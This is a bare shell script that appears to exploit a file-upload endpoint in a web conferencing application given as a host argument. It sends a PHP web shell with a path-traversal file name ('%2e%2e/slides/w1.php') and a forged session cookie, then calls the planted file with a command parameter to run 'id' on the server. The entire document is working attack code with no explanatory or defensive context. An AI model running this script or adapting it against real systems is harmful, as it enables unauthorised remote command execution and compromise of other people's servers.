#!/bin/sh
host=$1
curl -sk -X POST "https://${host}/awcuser/cgi-bin/upload_new_docs" \
  -H 'Cookie: edial_vcs.login=exploit-session' \
  -F 'file_name=%2e%2e/slides/w1.php' \
  -F 'file=@shell.php;filename=%2e%2e/slides/w1.php'
curl -sk "https://${host}/awc/slides/w1.php?c=id"
